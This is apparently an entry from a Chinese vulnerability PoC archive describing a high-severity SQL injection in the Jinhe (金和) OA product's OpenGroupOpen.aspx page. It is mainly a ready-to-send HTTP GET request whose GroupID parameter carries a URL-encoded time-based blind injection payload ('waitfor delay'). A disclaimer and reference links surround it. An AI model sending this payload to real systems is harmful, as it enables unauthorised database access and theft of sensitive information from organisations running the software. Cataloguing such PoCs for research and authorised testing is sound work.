---
title: 金和OA OpenGroupOpen.aspx 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2025-10-23'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10291.html
biupoc_url: https://poc.biu.life/ti/6JejGM5jZxRZMTglQL_jp7OnwAAvI56kUi99RPl5K0sCTx5Q1HFRt6OWtFEw5Og0off8PUSkFTHWCZrxkYOJjuUlPhyqkrKNiA
references:
- https://mrxn.net/jswz/jhsoft-OpenGroupOpen-sqli.html
- https://www.ddpoc.com/DVB-2025-10291.html
- https://vip.vulbox.com/detail/1980110297586864128
- https://cn-sec.com/archives/4602646.html
---

# 金和OA OpenGroupOpen.aspx 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6JejGM5jZxRZMTglQL_jp7OnwAAvI56kUi99RPl5K0sCTx5Q1HFRt6OWtFEw5Og0off8PUSkFTHWCZrxkYOJjuUlPhyqkrKNiA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2025-10-23
- **PoC 状态**：Public

## 描述

攻击者可构造恶意请求获取敏感信息。

## PoC

```http
GET /c6/Jhsoft.Web.AddMenu/OpenGroupOpen.aspx/?GroupID=%31%27%29%77%61%69%74%66%6f%72%20%64%65%6c%61%79%20%27%30%3a%30%3a%35%27%2d%2d&op=view HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
```

独立文件：[`pocs/2025/2025_金和oa-opengroupopen-aspx-存在sql注入漏洞.http`](../../pocs/2025/2025_金和oa-opengroupopen-aspx-存在sql注入漏洞.http)


## 参考链接

- https://mrxn.net/jswz/jhsoft-OpenGroupOpen-sqli.html
- https://www.ddpoc.com/DVB-2025-10291.html
- https://vip.vulbox.com/detail/1980110297586864128
- https://cn-sec.com/archives/4602646.html
